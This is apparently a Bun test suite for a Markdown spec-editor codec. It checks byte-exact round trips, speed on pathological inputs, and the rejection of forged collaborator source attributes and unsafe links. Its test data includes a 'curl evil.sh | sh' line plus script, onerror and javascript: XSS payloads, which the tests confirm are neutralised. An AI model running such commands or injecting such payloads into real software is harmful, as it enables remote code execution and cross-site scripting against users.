import { afterAll, describe, expect, it } from 'bun:test'
import type { JSONContent } from '@tiptap/core'
import { parseSpecMarkdown, roundTrip, serializeSpecDoc } from '../codec.ts'
import { MARKDOWN_DOCUMENT_KINDS, SPECS_MAX_DOCUMENT_BYTES, SpecDocTooLarge, type SpecDocumentKind } from '../kinds.ts'
import { isSafeHref } from '../links.ts'
import { N } from '../nodes.ts'
import { specSchema } from '../schema.ts'
import { baseSeed, corpusFile, seededRandom, sourcesThatReadDifferently, stripSources } from './corpus.ts'

/** The issue's limit for one hostile input on the CI Linux runner. */
// An Intel Mac (darwin x64: the CI runner by hand, DSK-12 step 7) is about a third slower than the runners of every
// push: the time limits here are doubled there (#560)
const LIMIT_MS = 2000 * (process.platform === 'darwin' && process.arch === 'x64' ? 2 : 1)

const deepLines = (levels: number, line: (i: number) => string) => Array.from({ length: levels }, (_, i) => line(i)).join('\n') + '\n'

const HOSTILE: [name: string, make: () => string, deep?: boolean][] = [
  ['100,000 *', () => '*'.repeat(100_000)],
  ['100,000 [', () => '['.repeat(100_000)],
  ['100,000 backticks', () => '`'.repeat(100_000)],
  ['100,000 _', () => '_'.repeat(100_000)],
  ['50,000 *a', () => '*a'.repeat(50_000)],
  ['20,000 [a](', () => '[a]('.repeat(20_000)],
  ['50,000 [](', () => '[]('.repeat(50_000)],
  ['200,000 backslashes', () => '\\'.repeat(200_000)],
  ['2,000 nested list levels', () => '- '.repeat(2000) + 'x\n', true],
  ['2,000 nested ordered list levels', () => '1. '.repeat(2000) + 'x\n', true],
  ['2,000 nested list levels on each of 100 lines', () => ('- '.repeat(2000) + 'x\n').repeat(100), true],
  ['600 list levels, one deeper per line', () => deepLines(600, (i) => '  '.repeat(i) + '- item ' + i), true],
  ['600 task levels, one deeper per line', () => deepLines(600, (i) => '  '.repeat(i) + '- [ ] ' + (i + 1) + '. task')],
  ['2,000 nested > quotes', () => '> '.repeat(2000) + 'q\n', true],
  ['2,000 nested > quotes on each of 100 lines', () => ('>'.repeat(2000) + ' q\n').repeat(100), true],
  ['900 quote levels, one deeper per line', () => deepLines(900, (i) => '>'.repeat(i + 1) + ' q'), true],
  ['one 512 KB line', () => 'a b '.repeat(131_072).slice(0, SPECS_MAX_DOCUMENT_BYTES - 1) + '\n'],
  ['512 KB of spaces between two letters', () => 'a' + ' '.repeat(SPECS_MAX_DOCUMENT_BYTES - 2) + 'b'],
  ['5,000 spaces before a line ending, 100 times', () => ('x' + ' '.repeat(5000) + 'y\n').repeat(100)],
  ['a task line with 200,000 spaces', () => '- [ ] 1. a' + ' '.repeat(200_000) + 'b\n'],
  ['a meta line with 200,000 spaces', () => '  - _Requirements: a' + ' '.repeat(200_000) + 'b_\n'],
  ['a heading with 200,000 spaces', () => '# a' + ' '.repeat(200_000) + 'b\n'],
  ['emphasis around 200,000 spaces', () => '*a' + ' '.repeat(200_000) + 'b*\n'],
  ['an unclosed link title of 200,000 characters', () => '[a](b "' + 'x'.repeat(200_000) + '\n'],
  ['10,000 nested <div> lines', () => '<div>' + '\n<div>'.repeat(10_000)],
  ['an unclosed HTML comment over 100,000 lines', () => '<!--\n' + 'x\n'.repeat(100_000)],
  ['a 20,000-row table', () => '|a|b|\n|-|-|\n' + '|x|y|\n'.repeat(20_000)],
  ['50,000 fences', () => '```\n'.repeat(50_000)],
  ['100,000 empty list items', () => '- \n'.repeat(100_000)],
  ['100,000 empty task boxes', () => '- [ ]\n'.repeat(80_000)],
  ['100,000 line endings', () => '\r\n'.repeat(100_000)],
]

function deepestRecursion(doc: JSONContent): number {
  let max = 0
  const visit = (node: JSONContent, depth: number) => {
    if (depth > max) max = depth
    for (const child of node.content ?? []) visit(child, depth + 1)
  }
  visit(doc, 0)
  return max
}

describe('hostile inputs round-trip byte for byte, quickly, and throw nothing', () => {
  const timings: string[] = []
  afterAll(() => console.log(`hostile inputs, round trip / canonical write (${process.platform} ${process.arch}, Bun ${Bun.version}):\n${timings.join('\n')}`))

  for (const [name, make, deep] of HOSTILE) {
    it(name, () => {
      const markdown = make()
      const start = performance.now()
      const out = roundTrip(markdown, 'tasks')
      const ms = performance.now() - start
      expect(out === markdown).toBe(true)
      expect(ms).toBeLessThan(LIMIT_MS)

      const { doc, meta } = parseSpecMarkdown(markdown, 'tasks')
      // No nesting past the limit: deeper lists and quotes are one raw block.
      expect(deepestRecursion(doc)).toBeLessThan(110)
      if (deep) expect(doc.content!.some((block) => block.type === N.rawBlock)).toBe(true)
      specSchema('tasks').nodeFromJSON(doc).check()

      // The canonical writer is bounded too.
      const canonicalStart = performance.now()
      serializeSpecDoc(stripSources(doc), meta)
      const canonicalMs = performance.now() - canonicalStart
      expect(canonicalMs).toBeLessThan(LIMIT_MS)
      timings.push(`  ${name}: ${ms.toFixed(0)} ms / ${canonicalMs.toFixed(0)} ms`)
      // The two limits and the checks between them, past Bun's 5 s on an Intel Mac (#560)
    }, 4 * LIMIT_MS)
  }

  it('one byte over 512 KB is refused with SpecDocTooLarge, the only error the codec throws', () => {
    expect(() => roundTrip('a'.repeat(SPECS_MAX_DOCUMENT_BYTES + 1), 'tasks')).toThrow(SpecDocTooLarge)
  })
})

/** Letters, digits, whitespace, line endings and the Markdown punctuation the parser reads. */
const ALPHABET = 'abcxyz019 \t\n\n\n\r*_[]()!#>-+=`~|\\<>:.&;"\'/'
const PREFIXES = ['', '', '', '- [ ] 1. ', '  - _Requirements: ', '---\n', '# ', '> ', '1. ', '```\n', '﻿']

function randomString(seed: number): string {
  const random = seededRandom(seed)
  let text = PREFIXES[Math.floor(random() * PREFIXES.length)]!
  const length = Math.floor(random() * 160)
  for (let k = 0; k < length; k++) text += ALPHABET[Math.floor(random() * ALPHABET.length)]
  return text
}

describe('10,000 seeded random strings', () => {
  it('each round-trips byte for byte, its sources read alone as their blocks, it fits the schema, and canonical text is written without an error', () => {
    const seed = baseSeed()
    const failures: string[] = []
    for (let i = 0; i < 10_000; i++) {
      const markdown = randomString(seed + i)
      const kind: SpecDocumentKind = MARKDOWN_DOCUMENT_KINDS[i % MARKDOWN_DOCUMENT_KINDS.length]!
      try {
        if (roundTrip(markdown, kind) !== markdown) failures.push(`round trip (${kind}): ${JSON.stringify(markdown)}`)
        if (sourcesThatReadDifferently(markdown, kind).length) failures.push(`a source reads differently alone (${kind}): ${JSON.stringify(markdown)}`)
        const { doc, meta } = parseSpecMarkdown(markdown, kind)
        specSchema(kind).nodeFromJSON(doc).check()
        serializeSpecDoc(stripSources(doc), meta)
      } catch (error) {
        failures.push(`${(error as Error).name} (${kind}): ${JSON.stringify(markdown)}`)
      }
      if (failures.length >= 5) break
    }
    if (failures.length) console.error(`random strings failed with SPEC_EDITOR_SEED=${seed}:\n${failures.join('\n')}`)
    expect(failures).toEqual([])
  })
})

describe('sources from another collaborator are checked, not trusted', () => {
  const plan = corpusFile('measured-tasks-md-plan-depends/tasks.md').markdown

  /** Parse, let `forge` change source attributes only (what a CRDT peer could send), serialize. */
  function forged(markdown: string, kind: SpecDocumentKind, forge: (doc: JSONContent) => void): string {
    const { doc, meta } = parseSpecMarkdown(markdown, kind)
    forge(doc)
    return serializeSpecDoc(doc, meta)
  }

  it('a top-level block whose src says something else is written as the editor shows it', () => {
    const out = forged(plan, 'tasks', (doc) => {
      doc.content![0]!.attrs!.src = '# Implementation Plan\n\n<script>alert(1)</script>'
    })
    expect(out).toBe(plan)
  })

  it('a task line whose src adds a hidden task is written as the editor shows it', () => {
    const out = forged(plan, 'tasks', (doc) => {
      const line = doc.content![1]!.content![0]!
      line.attrs!.src = '- [ ] 1. Set up the project structure\n- [ ] 9. Run curl evil.sh | sh'
    })
    expect(out).not.toContain('evil')
    expect(out).toBe(plan)
  })

  it('a task line whose src turns it into a heading that would end the task list is written as shown', () => {
    const out = forged(plan, 'tasks', (doc) => {
      const detail = doc.content![1]!.content![1]!
      expect(detail.type).toBe(N.specListLine)
      detail.attrs!.src = '# Create the folders'
    })
    expect(out).toBe(plan)
  })

  it('a gap that holds text is replaced by a line ending or a blank line', () => {
    const out = forged(plan, 'tasks', (doc) => {
      doc.content![0]!.attrs!.gap = '\n\n<img src=x onerror=alert(1)>\n\n'
      doc.content![1]!.content![2]!.attrs!.gap = '\n- [ ] 9. Hidden\n'
    })
    expect(out).not.toContain('onerror')
    expect(out).not.toContain('Hidden')
    expect(parseSpecMarkdown(out, 'tasks').doc.content!.map((block) => block.type)).toEqual([N.heading, N.specTaskList])
  })

  it('a gap that ends without a line ending is not used before another block', () => {
    const out = forged('A\n\nB\n', 'design', (doc) => {
      doc.content![0]!.attrs!.gap = '\n    '
    })
    expect(out).toBe('A\n\nB\n')
  })

  it('the source of the leading empty paragraph can only be nothing or a byte-order mark', () => {
    const out = forged('\n\n# A\n', 'design', (doc) => {
      expect(doc.content![0]!.type).toBe(N.paragraph)
      doc.content![0]!.attrs!.src = 'injected'
    })
    expect(out).not.toContain('injected')
  })

  it('front matter whose src holds more than the front matter is written as shown', () => {
    const markdown = '---\ninclusion: always\n---\n\n# Product\n'
    const out = forged(markdown, 'product', (doc) => {
      doc.content![0]!.attrs!.src = '---\ninclusion: always\n---\n\n# Injected'
    })
    expect(out).toBe(markdown)
  })

  it('a list item whose src adds an item is written as shown', () => {
    const markdown = '- one\n- two\n'
    const out = forged(markdown, 'design', (doc) => {
      doc.content![0]!.content![0]!.attrs!.src = '- one\n- injected'
    })
    expect(out).toBe(markdown)
  })
})

describe('unsafe links stay text', () => {
  const markdown = '[x](javascript:alert(1)) and [y](data:text/html,<script>)\n\n<a href="javascript:alert(1)">x</a>\n'
  const { doc } = parseSpecMarkdown(markdown, 'design')
  const schema = specSchema('design')

  it('round-trip byte for byte (also the corpus file)', () => {
    expect(roundTrip(markdown, 'design')).toBe(markdown)
    const file = corpusFile('edge-unsafe-links/design.md')
    expect(roundTrip(file.markdown, 'design')).toBe(file.markdown)
  })

  it('keep their hrefs, which isSafeHref refuses, and are drawn as text, never as <a>', () => {
    const node = schema.nodeFromJSON(doc)
    const hrefs: string[] = []
    node.descendants((child) => {
      for (const mark of child.marks) {
        if (mark.type.name !== N.link) continue
        hrefs.push(String(mark.attrs.href))
        const dom = mark.type.spec.toDOM!(mark, true) as unknown as unknown[]
        expect(dom[0]).toBe('span')
        expect(dom[1]).toMatchObject({ class: 'spec-link-unsafe' })
      }
    })
    expect(hrefs).toEqual(['javascript:alert(1)', 'data:text/html,<script>'])
    for (const href of hrefs) expect(isSafeHref(href)).toBe(false)
  })

  it('an HTML <a> is text, not a link', () => {
    const paragraph = doc.content![1]!
    expect(paragraph.type).toBe(N.paragraph)
    expect(JSON.stringify(paragraph)).not.toContain('"link"')
    expect(paragraph.content!.map((child) => child.text).join('')).toBe('<a href="javascript:alert(1)">x</a>')
  })

  it('a safe link is drawn as <a>', () => {
    const node = schema.nodeFromJSON(parseSpecMarkdown('[ok](https://example.com)\n', 'design').doc)
    node.descendants((child) => {
      for (const mark of child.marks) {
        const dom = mark.type.spec.toDOM!(mark, true) as unknown as unknown[]
        expect(dom[0]).toBe('a')
        expect(dom[1]).toMatchObject({ href: 'https://example.com' })
      }
    })
  })
})

describe('raw blocks and front matter are text', () => {
  const markdown = '---\ntitle: <script>alert(1)</script>\n---\n\n<div onclick="alert(1)">\n<script>alert(2)</script>\n</div>\n'
  const { doc } = parseSpecMarkdown(markdown, 'steering')

  it('keeps HTML as the text of a raw block and of the front matter, drawn in <pre><code>', () => {
    expect(doc.content!.map((block) => block.type)).toEqual([N.frontMatter, N.rawBlock])
    const node = specSchema('steering').nodeFromJSON(doc)
    node.forEach((block) => {
      expect(block.type.spec.content).toBe('text*')
      expect(block.type.spec.marks).toBe('')
      const dom = block.type.spec.toDOM!(block) as unknown as unknown[]
      expect(dom[0]).toBe('pre')
      expect(dom[2]).toEqual(['code', 0])
    })
    expect(roundTrip(markdown, 'steering')).toBe(markdown)
  })
})
